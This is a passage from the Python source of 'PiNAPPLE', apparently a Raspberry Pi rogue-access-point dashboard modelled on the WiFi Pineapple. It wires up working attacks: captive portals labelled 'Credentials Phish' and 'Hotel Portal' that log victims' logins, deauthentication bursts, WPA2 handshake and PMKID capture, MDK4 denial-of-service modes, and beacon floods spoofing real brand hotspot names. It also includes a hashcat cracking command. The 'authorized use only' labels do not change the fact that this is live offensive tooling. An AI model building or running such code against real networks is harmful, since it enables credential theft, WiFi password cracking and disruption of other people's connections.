    c = """{mn}<div style="display:grid;grid-template-columns:1fr 1fr;gap:24px">
<div>
<div class="sh"><span class="st">AP Configuration</span></div>
<div class="card">
<form method="POST"><input type="hidden" name="action" value="config">
<div class="fr">
  <div class="fg"><label>SSID</label><input name="ssid" value="{ssid}" maxlength="32"></div>
  <div class="fg"><label>Channel</label><select name="channel">{opts}</select></div>
</div>
<div class="fr">
  <div class="fg"><label>Mode</label><select name="mode">
    <option value="open">Open</option><option value="wpa2">WPA2-PSK</option>
  </select></div>
  <div class="fg"><label>TX Power</label><select name="txpower">
    <option value="low">Low</option><option value="medium" selected>Medium</option><option value="high">High</option>
  </select></div>
</div>
<button type="submit" class="btn btn-acc">Apply &amp; Restart</button>
</form>
<div style="margin-top:16px;display:flex;gap:8px">
<form method="POST" style="display:inline"><input type="hidden" name="action" value="start">
  <button class="btn btn-outline">&#9654; Start</button></form>
<form method="POST" style="display:inline"><input type="hidden" name="action" value="stop">
  <button class="btn btn-danger">&#9632; Stop</button></form>
</div></div></div>
<div>
<div class="sh"><span class="st">Status</span>
  <span class="badge {apb}">{aps}</span></div>
<div class="card"><div class="card-title">hostapd.conf</div>
<pre style="font-size:0.75rem;color:var(--dim);margin-top:8px;line-height:1.6;overflow-x:auto">{raw}</pre>
</div></div></div>""".format(mn=mn, ssid=h(cfg.get('ssid','PiNAPPLE')), opts=opts, raw=h(raw),
                              apb='bg' if ap_run else 'br', aps='Running' if ap_run else 'Stopped')
    return page('AP Control', c, 'ap')

@app.route('/logs')
@require_auth
def logs_page():
    c = """<div class="sh"><span class="st">System Logs</span>
<select id="ls" onchange="ul()" style="background:var(--card);border:1px solid var(--bdr);color:var(--txt);padding:6px 12px;border-radius:6px">
  <option value="all">All Logs</option>
  <option value="dnsmasq">dnsmasq</option>
  <option value="creds">credentials</option>
  <option value="scan">scanner</option>
</select></div>
<div class="log-area" id="la">Loading...</div>"""
    js = """<script>
async function ul(){
  const s=document.getElementById('ls').value;
  const r=await fetch('/api/logs?source='+s);const d=await r.json();
  const a=document.getElementById('la');
  a.innerHTML=d.lines.map(l=>{
    let c='li';const ll=l.toLowerCase();
    if(ll.includes('error')||ll.includes('fail'))c='le';
    else if(ll.includes('warn'))c='lw';
    else if(ll.includes('debug'))c='ld';
    return '<span class="'+c+'">'+l.replace(/</g,'&lt;')+'</span>';
  }).join('\\n');
  a.scrollTop=a.scrollHeight;
}
setInterval(ul,5000);ul();
</script>"""
    return page('Logs', c, 'logs', js)

@app.route('/api/logs')
@require_auth
def api_logs():
    source = request.args.get('source','all')
    files = {
        'all': glob.glob(LOG_DIR + '/*.log'),
        'dnsmasq': [LOG_DIR + '/dnsmasq.log'],
        'creds': [CREDS_LOG],
        'scan': [LOG_DIR + '/scanner.log'],
    }.get(source, [])
    lines = []
    for fp in files:
        try:
            r = subprocess.run(['tail','-n','50',fp], capture_output=True, text=True)
            lines.extend(r.stdout.splitlines())
        except Exception:
            pass
    return jsonify({'lines': lines[-100:]})

@app.route('/settings', methods=['GET','POST'])
@require_auth
def settings_page():
    msg = ''
    cfg = load_config()
    if request.method == 'POST':
        action = request.form.get('action')
        if action == 'portal_type':
            pt = request.form.get('portal_type','creds')
            src = '/opt/pinapple/portal/{}.html'.format(pt)
            if os.path.exists(src):
                if os.path.lexists(ACTIVE_PORTAL):
                    os.remove(ACTIVE_PORTAL)
                os.symlink(src, ACTIVE_PORTAL)
                cfg['portal_type'] = pt
                save_config(cfg)
                subprocess.run(['systemctl','reload','nginx'])
                msg = '<span style="color:var(--grn)">Portal set to {}</span>'.format(pt)
        elif action == 'password':
            pw = request.form.get('new_password','')
            if pw == 'pinapple':
                msg = '<span style="color:var(--red)">Choose something other than the default password.</span>'
            elif len(pw) >= 8:
                cfg['password_hash'] = generate_password_hash(pw)
                cfg['must_change_password'] = False
                save_config(cfg)
                msg = '<span style="color:var(--grn)">Password updated.</span>'
            else:
                msg = '<span style="color:var(--red)">Password must be at least 8 chars.</span>'

    portals = [('creds','Credentials Phish','Email + password'),
               ('hotel','Hotel Portal','Room + last name'),
               ('splash','Splash Page','Terms only')]
    popts = ''.join("""<label style="display:flex;align-items:center;gap:12px;padding:12px;border:1px solid var(--{bdr});border-radius:8px;cursor:pointer">
<input type="radio" name="portal_type" value="{p}" {chk}>
<div><div style="font-weight:500">{n}</div><div style="font-size:0.75rem;color:var(--dim)">{d}</div></div>
</label>""".format(p=p, n=n, d=d,
                   bdr='acc' if cfg.get('portal_type')==p else 'bdr',
                   chk='checked' if cfg.get('portal_type')==p else '')
        for p,n,d in portals)

    mn = '<div style="padding:12px;background:rgba(0,212,170,0.1);border-radius:8px;margin-bottom:16px">{}</div>'.format(msg) if msg else ''
    c = """{mn}<div style="display:grid;grid-template-columns:1fr 1fr;gap:24px">
<div>
<div class="sh"><span class="st">Portal Type</span></div>
<div class="card">
<form method="POST"><input type="hidden" name="action" value="portal_type">
<div style="display:flex;flex-direction:column;gap:8px;margin-bottom:16px">{popts}</div>
<button type="submit" class="btn btn-acc">Save Portal Type</button>
</form></div></div>
<div>
<div class="sh"><span class="st">Security</span></div>
<div class="card">
<form method="POST"><input type="hidden" name="action" value="password">
<div class="fg" style="margin-bottom:16px">
  <label>New Dashboard Password</label>
  <input type="password" name="new_password" placeholder="Min 8 characters">
</div>
<button type="submit" class="btn btn-acc">Change Password</button>
</form></div></div></div>""".format(mn=mn, popts=popts)
    c += '<div style="margin-top:24px"><div class="sh"><span class="st">Evil Portal Test</span><span style="font-size:0.75rem;color:var(--dim)">Preview and verify your active captive portal</span></div><div style="display:grid;grid-template-columns:1.2fr 0.8fr;gap:16px"><div class="card" style="padding:0;overflow:hidden"><div style="padding:14px 16px;border-bottom:1px solid var(--bdr);display:flex;align-items:center;justify-content:space-between"><span class="card-title" style="margin:0">Live Preview (10.0.0.1)</span><div style="display:flex;gap:8px"><button class="btn btn-outline" style="padding:4px 10px;font-size:0.75rem" onclick="document.getElementById(\'pf\').src=\'http://10.0.0.1/?r=\'+Date.now()">&#8635; Reload</button><a href="http://10.0.0.1/" target="_blank" class="btn btn-outline" style="padding:4px 10px;font-size:0.75rem">&#8599; Open</a></div></div><iframe id="pf" src="http://10.0.0.1/" width="100%" height="360" style="border:none;display:block;background:#fff"></iframe></div><div class="card"><div class="card-title">Submit Test Credentials</div><p style="font-size:0.78rem;color:var(--dim);margin:8px 0 14px;line-height:1.6">Send fake data through the portal to verify credential capture is working.</p><div class="fg" style="margin-bottom:10px"><label>Test Email</label><input id="pt-email" value="test@example.com"></div><div class="fg" style="margin-bottom:14px"><label>Test Password</label><input id="pt-pw" value="TestPassword123"></div><button class="btn btn-acc" onclick="ptSubmit()" style="margin-bottom:12px;width:100%">Submit Test Entry</button><div id="pt-msg" style="font-size:0.8rem;color:var(--acc);margin-bottom:12px"></div><div class="card-title">Last 5 Captures</div><div id="pt-creds" style="margin-top:8px;font-size:0.78rem"></div></div></div></div>'
    return page('Settings', c, 'settings', '<script>async function ptSubmit(){const email=document.getElementById(\'pt-email\').value;const pw=document.getElementById(\'pt-pw\').value;const msg=document.getElementById(\'pt-msg\');msg.textContent=\'Submitting...\';try{const fd=new FormData();fd.append(\'email\',email);fd.append(\'password\',pw);await fetch(\'http://10.0.0.1/portal/submit\',{method:\'POST\',body:fd,mode:\'no-cors\'});msg.textContent=\'Sent! Check captures below.\';msg.style.color=\'var(--grn)\';setTimeout(loadCaptures,1000);}catch(e){msg.textContent=\'Sent (no-cors - check /creds page)\';msg.style.color=\'var(--warn)\';}}async function loadCaptures(){const r=await(await fetch(\'/api/creds\')).json();const box=document.getElementById(\'pt-creds\');if(!r.length){box.innerHTML=\'<span style="color:var(--dim)">No captures yet.</span>\';return;}box.innerHTML=r.slice(-5).reverse().map(c=>\'<div style="padding:6px 0;border-bottom:1px solid var(--bdr)">\'+\'<span style="color:var(--dim);font-size:0.7rem">\'+esc(c.timestamp)+\'</span><br>\'+\'<span style="color:var(--acc)">\'+esc(JSON.stringify(c.data))+\'</span></div>\').join(\'\');}loadCaptures();</script>')


# ============================================================
# WLAN1 ATTACK FEATURES
# ============================================================

PROBES_LOG   = '/var/log/pinapple/probes.json'
TRACKER_LOG  = '/var/log/pinapple/clients_seen.json'
BEACON_PID   = '/var/run/pinapple-beacon.pid'
BEACON_SSIDS = '/etc/pinapple/beacon_ssids.txt'
PCAP_DIR     = '/var/log/pinapple'

_hs_jobs = {}  # job_id -> {'status','output','pcap'}
_beacon_proc = [None]

def get_probes():
    out = []
    try:
        with open(PROBES_LOG) as f:
            for line in f:
                try: out.append(json.loads(line.strip()))
                except Exception: pass
    except Exception: pass
    return out

def get_tracker():
    out = []
    try:
        with open(TRACKER_LOG) as f:
            for line in f:
                try: out.append(json.loads(line.strip()))
                except Exception: pass
    except Exception: pass
    return sorted(out, key=lambda x: x.get('last_seen',''), reverse=True)

# ---- API ----

@app.route('/api/probes')
@require_auth
def api_probes():
    return jsonify(sorted(get_probes(), key=lambda x: x.get('last_seen',''), reverse=True))

@app.route('/api/tracker')
@require_auth
def api_tracker():
    return jsonify(get_tracker())

@app.route('/api/wlan1/deauth', methods=['POST'])
@require_auth
def api_deauth():
    d = request.json or {}
    bssid  = d.get('bssid','').strip()
    client = d.get('client','FF:FF:FF:FF:FF:FF').strip() or 'FF:FF:FF:FF:FF:FF'
    try:
        count = int(d.get('count', 64))
    except (TypeError, ValueError):
        count = 64
    if not bssid:
        return jsonify({'ok': False, 'error': 'bssid required'})
    if not _valid_mac(bssid):
        return jsonify({'ok': False, 'error': 'invalid bssid'})
    if not _valid_mac(client):
        return jsonify({'ok': False, 'error': 'invalid client mac'})
    count = max(1, min(count, 500))
    try:
        r = subprocess.run(
            ['python3', '/usr/local/bin/pinapple-deauth', bssid, client, str(count), 'wlan1'],
            capture_output=True, text=True, timeout=60)
        output = r.stdout + r.stderr
        return jsonify({'ok': r.returncode == 0, 'output': output})
    except subprocess.TimeoutExpired:
        return jsonify({'ok': False, 'error': 'timeout'})
    except Exception as e:
        return jsonify({'ok': False, 'error': str(e)})

@app.route('/api/wlan1/handshake', methods=['POST'])
@require_auth
def api_handshake_start():
    d = request.json or {}
    bssid   = d.get('bssid','').strip()
    try:
        channel = str(max(1, min(int(d.get('channel', 6)), 14)))
    except (TypeError, ValueError):
        channel = '6'
    client  = d.get('client','FF:FF:FF:FF:FF:FF').strip() or 'FF:FF:FF:FF:FF:FF'
    if not bssid:
        return jsonify({'ok': False, 'error': 'bssid required'})
    if not _valid_mac(bssid):
        return jsonify({'ok': False, 'error': 'invalid bssid'})
    if not _valid_mac(client):
        return jsonify({'ok': False, 'error': 'invalid client mac'})
    job_id = uuid.uuid4().hex[:8]
    pcap_path = f'{PCAP_DIR}/hs_{job_id}.pcap'
    # Evict oldest finished jobs so the in-memory store can't grow forever.
    if len(_hs_jobs) >= 50:
        for old in [k for k, v in list(_hs_jobs.items())
                    if v.get('status') != 'running'][:len(_hs_jobs) - 49]:
            _hs_jobs.pop(old, None)
    _hs_jobs[job_id] = {'status': 'running', 'output': '', 'pcap': None}

    def run():
        try:
            r = subprocess.run(
                ['python3', '/usr/local/bin/pinapple-handshake',
                 bssid, channel, pcap_path, client],
                capture_output=True, text=True, timeout=45)
            output = r.stdout + r.stderr
            if r.returncode == 0 and os.path.exists(pcap_path):
                _hs_jobs[job_id] = {'status': 'success', 'output': output,
                                    'pcap': f'hs_{job_id}.pcap'}
            else:
                _hs_jobs[job_id] = {'status': 'failed', 'output': output, 'pcap':
                                    f'hs_{job_id}.pcap' if os.path.exists(pcap_path) else None}
        except subprocess.TimeoutExpired:
            _hs_jobs[job_id] = {'status': 'timeout', 'output': 'Timed out after 45s', 'pcap': None}
        except Exception as e:
            _hs_jobs[job_id] = {'status': 'error', 'output': str(e), 'pcap': None}

    threading.Thread(target=run, daemon=True).start()
    return jsonify({'ok': True, 'job_id': job_id})

@app.route('/api/wlan1/handshake/<job_id>')
@require_auth
def api_handshake_status(job_id):
    job = _hs_jobs.get(job_id)
    if not job:
        return jsonify({'ok': False, 'error': 'unknown job'})
    return jsonify({'ok': True, **job})

@app.route('/api/wlan1/beacon-flood/start', methods=['POST'])
@require_auth
def api_beacon_start():
    d = request.json or {}
    ssids = d.get('ssids', [])
    if not ssids:
        return jsonify({'ok': False, 'error': 'ssids list required'})
    # Stop existing
    if _beacon_proc[0] and _beacon_proc[0].poll() is None:
        _beacon_proc[0].terminate()
    # Write ssids file
    with open(BEACON_SSIDS, 'w') as f:
        f.write('\n'.join(ssids[:50]))
    # Redirect output to a log file, never an unread PIPE: a long-running child
    # whose PIPE fills (~64KB) blocks forever with nobody draining it.
    log = open(os.path.join(LOG_DIR, 'beacon-flood.log'), 'ab')
    proc = subprocess.Popen(
        ['python3', '/usr/local/bin/pinapple-beacon-flood', BEACON_SSIDS, 'wlan1'],
        stdout=log, stderr=subprocess.STDOUT)
    _beacon_proc[0] = proc
    with open(BEACON_PID, 'w') as f:
        f.write(str(proc.pid))
    return jsonify({'ok': True, 'pid': proc.pid, 'ssid_count': len(ssids)})

@app.route('/api/wlan1/beacon-flood/stop', methods=['POST'])
@require_auth
def api_beacon_stop():
    _kill_proc(_beacon_proc, BEACON_PID)
    return jsonify({'ok': True, 'stopped': True})

@app.route('/api/wlan1/beacon-flood/status')
@require_auth
def api_beacon_status():
    running, pid = _proc_running(_beacon_proc, BEACON_PID)
    ssids = []
    try:
        with open(BEACON_SSIDS) as f:
            ssids = [l.strip() for l in f if l.strip()]
    except Exception: pass
    return jsonify({'running': running, 'pid': pid, 'ssids': ssids})

@app.route('/api/wlan1/pcap/<filename>')
@require_auth
def api_pcap_download(filename):
    if not re.match(r'^hs_[a-f0-9]{8}\.pcap$', filename):
        return Response('Invalid filename', 403)
    fpath = os.path.join(PCAP_DIR, filename)
    if not os.path.exists(fpath):
        return Response('Not found', 404)
    with open(fpath, 'rb') as f:
        data = f.read()
    return Response(data, mimetype='application/octet-stream',
                   headers={'Content-Disposition': f'attachment; filename={filename}'})

# ---- WLAN1 PAGE ----

@app.route('/wlan1')
@require_auth
def wlan1_page():
    probes  = get_probes()
    tracker = get_tracker()
    networks = get_recon()

    # Build network options for deauth dropdown
    net_opts = '<option value="">-- manual entry --</option>' + \
        ''.join('<option value="{b}">{s} ({b})</option>'.format(
            b=h(n.get('bssid','')), s=h(n.get('ssid','?') or n.get('bssid','')))
            for n in sorted(networks, key=lambda x: x.get('signal',0), reverse=True)
            if n.get('bssid'))

    # Probe table rows
    probe_rows = ''.join(
        '<tr><td><code style="font-size:0.75rem">{mac}</code></td>'
        '<td><strong>{ssid}</strong></td>'
        '<td style="font-size:0.75rem;color:var(--dim)">{first}</td>'
        '<td style="font-size:0.75rem;color:var(--dim)">{last}</td>'
        '<td style="text-align:center">{cnt}</td></tr>'.format(
            mac=h(p.get('mac','')), ssid=h(p.get('ssid','')),
            first=h(p.get('first_seen','')), last=h(p.get('last_seen','')),
            cnt=h(p.get('count',1)))
        for p in sorted(probes, key=lambda x: x.get('last_seen',''), reverse=True)
    ) or '<tr><td colspan="5" style="text-align:center;color:var(--dim)">No probes captured yet — scanning wlan1...</td></tr>'

    # Tracker table rows
    def pt_badges(pt_dict):
        colors = {'probe-req':'bb','beacon':'bg','data':'bw','deauth':'br','mgmt':'','assoc-req':'bb'}
        return ' '.join('<span class="badge {}">{}</span>'.format(
            colors.get(k,''), h(k)) for k,v in sorted(pt_dict.items(), key=lambda x: -x[1])[:4])

    tracker_rows = ''.join(
        '<tr><td><code style="font-size:0.75rem">{mac}</code></td>'
        '<td style="font-size:0.75rem;color:var(--dim)">{first}</td>'
        '<td style="font-size:0.75rem;color:var(--dim)">{last}</td>'
        '<td>{types}</td>'
        '<td style="font-size:0.75rem;color:var(--acc)">{ssids}</td>'
        '<td style="text-align:center">{cnt}</td></tr>'.format(
            mac=h(t.get('mac','')),
            first=h(t.get('first_seen','')), last=h(t.get('last_seen','')),
            types=pt_badges(t.get('packet_types',{})),
            ssids=', '.join(h(s) for s in t.get('ssids',[])[:3]),
            cnt=h(t.get('count',0)))
        for t in tracker[:100]
    ) or '<tr><td colspan="6" style="text-align:center;color:var(--dim)">No devices seen yet — monitoring wlan1...</td></tr>'

    content = """
<div class="tab-bar">
  <button class="btn btn-outline" onclick="showTab('probes')" id="tab-probes">&#128246; Probes ({np})</button>
  <button class="btn btn-outline" onclick="showTab('tracker')" id="tab-tracker">&#128202; Tracker ({nt})</button>
  <button class="btn btn-outline" onclick="showTab('deauth')" id="tab-deauth">&#9889; Deauth</button>
  <button class="btn btn-outline" onclick="showTab('handshake')" id="tab-handshake">&#128274; Handshake</button>
  <button class="btn btn-outline" onclick="showTab('beacon')" id="tab-beacon">&#128225; Beacon Flood</button>
  <button class="btn btn-outline" onclick="showTab('mdk4')" id="tab-mdk4">&#9881; MDK4</button>
  <button class="btn btn-outline" onclick="showTab('pmkid')" id="tab-pmkid">&#128477; PMKID</button>
</div>

<!-- PROBES TAB -->
<div id="pane-probes" class="tab-pane">
  <div class="sh"><span class="st">Probe Requests — Devices searching for SSIDs</span>
    <span style="font-size:0.75rem;color:var(--dim)">Auto-refresh 5s</span></div>
  <div class="twrap"><table>
    <thead><tr><th>Device MAC</th><th>SSID Searching For</th><th>First Seen</th><th>Last Seen</th><th>Count</th></tr></thead>
    <tbody id="probe-tbody">{probe_rows}</tbody>
  </table></div>
</div>

<!-- DEAUTH TAB -->
<div id="pane-deauth" class="tab-pane" style="display:none">
  <div class="sh"><span class="st">Deauthentication Attack</span>
    <span style="color:var(--warn);font-size:0.75rem">&#9888; Authorized networks only</span></div>
  <div class="card" style="max-width:600px">
    <div class="fr">
      <div class="fg">
        <label>Target AP (BSSID)</label>
        <select id="da-net-sel" onchange="fillBssid(this.value)" style="background:var(--bg);border:1px solid var(--bdr);color:var(--txt);padding:10px 14px;border-radius:8px;font-size:0.875rem">
          {net_opts}
        </select>
      </div>
      <div class="fg">
        <label>AP BSSID (manual)</label>
        <input id="da-bssid" placeholder="AA:BB:CC:DD:EE:FF" style="text-transform:uppercase">
      </div>
    </div>
    <div class="fr">
      <div class="fg">
        <label>Client MAC (FF:FF:FF:FF:FF:FF = broadcast)</label>
        <input id="da-client" value="FF:FF:FF:FF:FF:FF" style="text-transform:uppercase">
      </div>
      <div class="fg">
        <label>Burst Count: <span id="da-count-label">64</span></label>
        <input type="range" id="da-count" min="10" max="500" value="64"
               oninput="document.getElementById('da-count-label').textContent=this.value"
               style="width:100%;margin-top:8px">
      </div>
    </div>
    <button class="btn btn-danger" onclick="fireDeauth()">&#9889; Send Deauth</button>
    <div id="da-output" style="margin-top:12px;font-family:monospace;font-size:0.8rem;color:var(--acc);white-space:pre-wrap"></div>
  </div>
</div>

<!-- HANDSHAKE TAB -->
<div id="pane-handshake" class="tab-pane" style="display:none">
  <div class="sh"><span class="st">WPA2 Handshake Capture</span>
    <span style="color:var(--warn);font-size:0.75rem">&#9888; Authorized networks only</span></div>
  <div class="card" style="max-width:600px">
    <div class="fr">
      <div class="fg">
        <label>Target AP (from recon)</label>
        <select id="hs-net-sel" onchange="fillHsBssid(this.value)" style="background:var(--bg);border:1px solid var(--bdr);color:var(--txt);padding:10px 14px;border-radius:8px;font-size:0.875rem">
          {net_opts2}
        </select>
      </div>
      <div class="fg">
        <label>BSSID</label>
        <input id="hs-bssid" placeholder="AA:BB:CC:DD:EE:FF" style="text-transform:uppercase">
      </div>
    </div>
    <div class="fr">
      <div class="fg">
        <label>Channel</label>
        <input id="hs-channel" type="number" value="6" min="1" max="13">
      </div>
      <div class="fg">
        <label>Client MAC (optional, FF:FF:FF:FF:FF:FF = broadcast)</label>
        <input id="hs-client" value="FF:FF:FF:FF:FF:FF" style="text-transform:uppercase">
      </div>
    </div>
    <button class="btn btn-accent" onclick="startHandshake()" id="hs-btn">&#128274; Start Capture</button>
    <div id="hs-status" style="margin-top:16px;padding:12px;background:var(--bg);border-radius:8px;font-family:monospace;font-size:0.8rem;display:none"></div>
  </div>
</div>

<!-- BEACON FLOOD TAB -->
<div id="pane-beacon" class="tab-pane" style="display:none">
  <div class="sh"><span class="st">Beacon Flood</span>
    <span style="color:var(--warn);font-size:0.75rem">&#9888; Authorized lab use only</span></div>
  <div style="display:grid;grid-template-columns:1fr 1fr;gap:16px">
  <div class="card">
    <div class="card-title">SSID List (one per line, max 50)</div>
    <textarea id="bf-ssids" rows="12"
      style="width:100%;background:var(--bg);border:1px solid var(--bdr);color:var(--txt);
             padding:10px;border-radius:8px;font-size:0.8rem;font-family:monospace;margin-top:8px;resize:vertical"
      placeholder="Free WiFi&#10;Starbucks WiFi&#10;xfinitywifi&#10;Hotel Guest&#10;ATT Wi-Fi">Free WiFi
Starbucks WiFi
xfinitywifi
Hotel Guest WiFi
ATT Wi-Fi
CableWiFi
XFINITY
TWC WiFi Passpoint
Airport Free WiFi
_The Coffee Bean_
hhonors
Marriott_GUEST
Boingo Hotspot
Google Starbucks
optimumwifi</textarea>
    <div style="display:flex;gap:8px;margin-top:12px">
      <button class="btn btn-danger" onclick="startFlood()" id="bf-start">&#128225; Start Flood</button>
      <button class="btn btn-outline" onclick="stopFlood()" id="bf-stop">&#9632; Stop</button>
    </div>
  </div>
  <div class="card">
    <div class="card-title">Status</div>
    <div id="bf-status" style="margin-top:8px;font-size:0.85rem;color:var(--dim)">Idle</div>
    <div id="bf-active-ssids" style="margin-top:12px"></div>
  </div>
  </div>
</div>

<!-- TRACKER TAB -->
<div id="pane-tracker" class="tab-pane" style="display:none">
  <div class="sh"><span class="st">All Devices Seen on wlan1 ({nt} total)</span>
    <span style="font-size:0.75rem;color:var(--dim)">Auto-refresh 10s</span></div>
  <div class="twrap"><table>
    <thead><tr><th>MAC Address</th><th>First Seen</th><th>Last Seen</th><th>Packet Types</th><th>Probed SSIDs</th><th>Pkts</th></tr></thead>
    <tbody id="tracker-tbody">{tracker_rows}</tbody>
  </table></div>
</div>

<!-- MDK4 TAB -->
<div id="pane-mdk4" class="tab-pane" style="display:none">
  <div class="sh"><span class="st">MDK4 Attack Suite</span>
    <span style="color:var(--warn);font-size:0.75rem">&#9888; Authorized use only</span></div>
  <div style="display:grid;grid-template-columns:repeat(2,1fr);gap:16px">
  <div class="card">
    <div class="card-title" style="margin-bottom:12px">Attack Mode &amp; Target</div>
    <div class="fg" style="margin-bottom:12px"><label>Mode</label>
    <select id="mdk4-mode" style="background:var(--bg);border:1px solid var(--bdr);color:var(--txt);padding:10px 14px;border-radius:8px;font-size:0.875rem">
      <option value="d">d &mdash; Deauth Flood (disconnect clients from AP)</option>
      <option value="b">b &mdash; Beacon Flood (spam fake SSID beacons)</option>
      <option value="a">a &mdash; Auth DoS (overwhelm AP association table)</option>
      <option value="e">e &mdash; EAPOL Logoff (silently kick WPA clients)</option>
    </select></div>
    <div class="fg" style="margin-bottom:12px"><label>Target BSSID (blank = all)</label>
    <input id="mdk4-target" placeholder="AA:BB:CC:DD:EE:FF" style="text-transform:uppercase"></div>
    <div class="fg" style="margin-bottom:16px"><label>Beacon SSIDs (mode b, one per line)</label>
    <textarea id="mdk4-ssids" rows="4" style="background:var(--bg);border:1px solid var(--bdr);color:var(--txt);padding:8px;border-radius:8px;font-size:0.8rem;width:100%">Free WiFi
Hotel Guest
Starbucks WiFi</textarea></div>
    <div style="display:flex;gap:8px">
      <button class="btn btn-danger" onclick="mdk4Start()">&#9654; Start MDK4</button>
      <button class="btn btn-outline" onclick="mdk4Stop()">&#9632; Stop</button>
    </div>
  </div>
  <div class="card">
    <div class="card-title">Status</div>
    <div id="mdk4-status-box" style="margin-top:8px"><span class="badge br">Idle</span></div>
    <div style="margin-top:16px;font-size:0.8rem;color:var(--dim);line-height:1.9">
      <strong style="color:var(--txt)">Mode reference</strong><br>
      <span class="badge br">d</span> Deauth &mdash; kicks devices off AP<br>
      <span class="badge bw">b</span> Beacon &mdash; floods airspace with fake SSIDs<br>
      <span class="badge bb">a</span> Auth DoS &mdash; fills AP association table<br>
      <span class="badge bg">e</span> EAPOL &mdash; silent WPA client disconnect
    </div>
  </div></div>
</div>

<!-- PMKID TAB -->
<div id="pane-pmkid" class="tab-pane" style="display:none">
  <div class="sh"><span class="st">PMKID Capture &mdash; Clientless WPA2</span>
    <span style="color:var(--warn);font-size:0.75rem">&#9888; Authorized use only</span></div>
  <div style="display:grid;grid-template-columns:1fr 1fr;gap:16px">
  <div class="card">
    <p style="font-size:0.8rem;color:var(--dim);margin-bottom:16px;line-height:1.6">
    Uses <strong>hcxdumptool</strong> to extract the WPA2 PMKID hash without waiting for a
    4-way handshake. No client association required.</p>
    <div class="fg" style="margin-bottom:12px"><label>Target BSSID (blank = all APs)</label>
    <input id="pmkid-bssid-wl" placeholder="AA:BB:CC:DD:EE:FF" style="text-transform:uppercase"></div>
    <div style="display:flex;gap:8px;margin-bottom:12px">
      <button class="btn btn-acc" onclick="pmkidStart()">&#9654; Start Capture</button>
      <button class="btn btn-outline" onclick="pmkidStop()">&#9632; Stop + Convert</button>
    </div>
    <div id="pmkid-status-wl" style="font-size:0.8rem;color:var(--acc)"></div>
  </div>
  <div class="card">
    <div class="card-title">Captured Files</div>
    <div id="pmkid-files-wl" style="margin-top:8px;font-size:0.8rem;color:var(--dim)">None yet</div>
    <hr style="border-color:var(--bdr);margin:12px 0">
    <div style="font-size:0.8rem;color:var(--dim);line-height:1.8">
      <strong style="color:var(--txt)">Workflow</strong><br>
      1. Start capture (wlan1 enters monitor mode)<br>
      2. Wait 30&ndash;60s for PMKID packets<br>
      3. Stop &mdash; auto-converts to <code>.22000</code><br>
      4. Download from <a href="/loot" style="color:var(--acc)">Loot</a> and crack with:<br>
      <code style="font-size:0.75rem">hashcat -m 22000 hash.22000 wordlist.txt</code>
    </div>
  </div></div>
</div>
""".format(
        np=len(probes), nt=len(tracker),
        probe_rows=probe_rows, tracker_rows=tracker_rows,
        net_opts=net_opts, net_opts2=net_opts,
    )

    js = r"""<script>
function showTab(name) {
  document.querySelectorAll('.tab-pane').forEach(p => p.style.display='none');
  document.getElementById('pane-'+name).style.display='';
  document.querySelectorAll('[id^="tab-"]').forEach(b => {b.classList.remove('active-tab');});
  const btn = document.getElementById('tab-'+name);
  if (btn) { btn.classList.add('active-tab'); }
}
showTab('probes');

async function mdk4Start(){
  const mode=document.getElementById('mdk4-mode').value;
  const target=document.getElementById('mdk4-target').value.trim();
  const ssids=document.getElementById('mdk4-ssids').value.split('\n').filter(Boolean);
  const body={mode:mode};
  if(target)body.bssid=target;
  if(mode==='b')body.ssids=ssids;
  const r=await api('/api/mdk4/start','POST',body);
  const box=document.getElementById('mdk4-status-box');
  box.innerHTML=r.ok?'<span class="badge br">RUNNING PID '+r.pid+' mode='+r.mode+'</span>':'<span class="badge br">Error: '+r.error+'</span>';
}
async function mdk4Stop(){
  await api('/api/mdk4/stop','POST');
  document.getElementById('mdk4-status-box').innerHTML='<span class="badge br">Idle</span>';
}
async function pmkidStart(){
  const bssid=document.getElementById('pmkid-bssid-wl').value.trim();
  const r=await api('/api/pmkid/start','POST',{bssid:bssid});
  document.getElementById('pmkid-status-wl').textContent=r.ok?'Capturing to '+r.output:'Error: '+r.error;
}
async function pmkidStop(){
  document.getElementById('pmkid-status-wl').textContent='Stopping...';
  const r=await api('/api/pmkid/stop','POST');
  document.getElementById('pmkid-status-wl').textContent=r.ok?'Stopped'+(r.converted?' - Converted: '+r.converted:''):'Error';
  refreshPmkidFiles();
}
async function refreshPmkidFiles(){
  const r=await(await fetch('/api/pmkid/status')).json();
  const box=document.getElementById('pmkid-files-wl');
  if(!r.files||!r.files.length){box.textContent='None yet';return;}
  box.innerHTML=r.files.map(f=>'<div style="margin:4px 0"><code style="font-size:0.75rem">'+f+'</code> <a href="/api/loot/download/'+f+'" style="font-size:0.75rem;color:var(--acc)">&#8681;</a></div>').join('');
}
refreshPmkidFiles();

function fillBssid(v) { if(v) document.getElementById('da-bssid').value=v; }
function fillHsBssid(v) {
  if (!v) return;
  document.getElementById('hs-bssid').value = v;
  // try to fill channel from recon data
}

async function fireDeauth() {
  const bssid = document.getElementById('da-bssid').value.trim();
  const client = document.getElementById('da-client').value.trim() || 'FF:FF:FF:FF:FF:FF';
  const count = parseInt(document.getElementById('da-count').value);
  if (!bssid) { alert('Enter a BSSID'); return; }
  const out = document.getElementById('da-output');
  out.textContent = 'Sending...';
  const r = await api('/api/wlan1/deauth', 'POST', {bssid, client, count});
  out.textContent = r.output || (r.error || 'Error');
  out.style.color = r.ok ? 'var(--grn)' : 'var(--red)';
}

let hsJobId = null;
let hsPoll = null;

async function startHandshake() {
  const bssid = document.getElementById('hs-bssid').value.trim();
  const channel = document.getElementById('hs-channel').value;
  const client = document.getElementById('hs-client').value.trim() || 'FF:FF:FF:FF:FF:FF';
  if (!bssid) { alert('Enter a BSSID'); return; }
  document.getElementById('hs-btn').textContent = 'Running...';
  document.getElementById('hs-btn').disabled = true;
  const st = document.getElementById('hs-status');
  st.style.display = '';
  st.style.color = 'var(--txt)';
  st.textContent = '[*] Starting capture on ' + bssid + ' ch' + channel + '...\n';
  const r = await api('/api/wlan1/handshake', 'POST', {bssid, channel, client});
  if (!r.ok) { st.textContent = 'Error: ' + r.error; return; }
  hsJobId = r.job_id;
  hsPoll = setInterval(async () => {
    const s = await api('/api/wlan1/handshake/' + hsJobId, 'GET');
    st.textContent = s.output || '';
    if (s.status !== 'running') {
      clearInterval(hsPoll);
      document.getElementById('hs-btn').textContent = 'Start Capture';
      document.getElementById('hs-btn').disabled = false;
      if (s.status === 'success' && s.pcap) {
        st.textContent += '\n[+] HANDSHAKE CAPTURED!\n';
        st.style.color = 'var(--grn)';
        const dl = document.createElement('a');
        dl.href = '/api/wlan1/pcap/' + s.pcap;
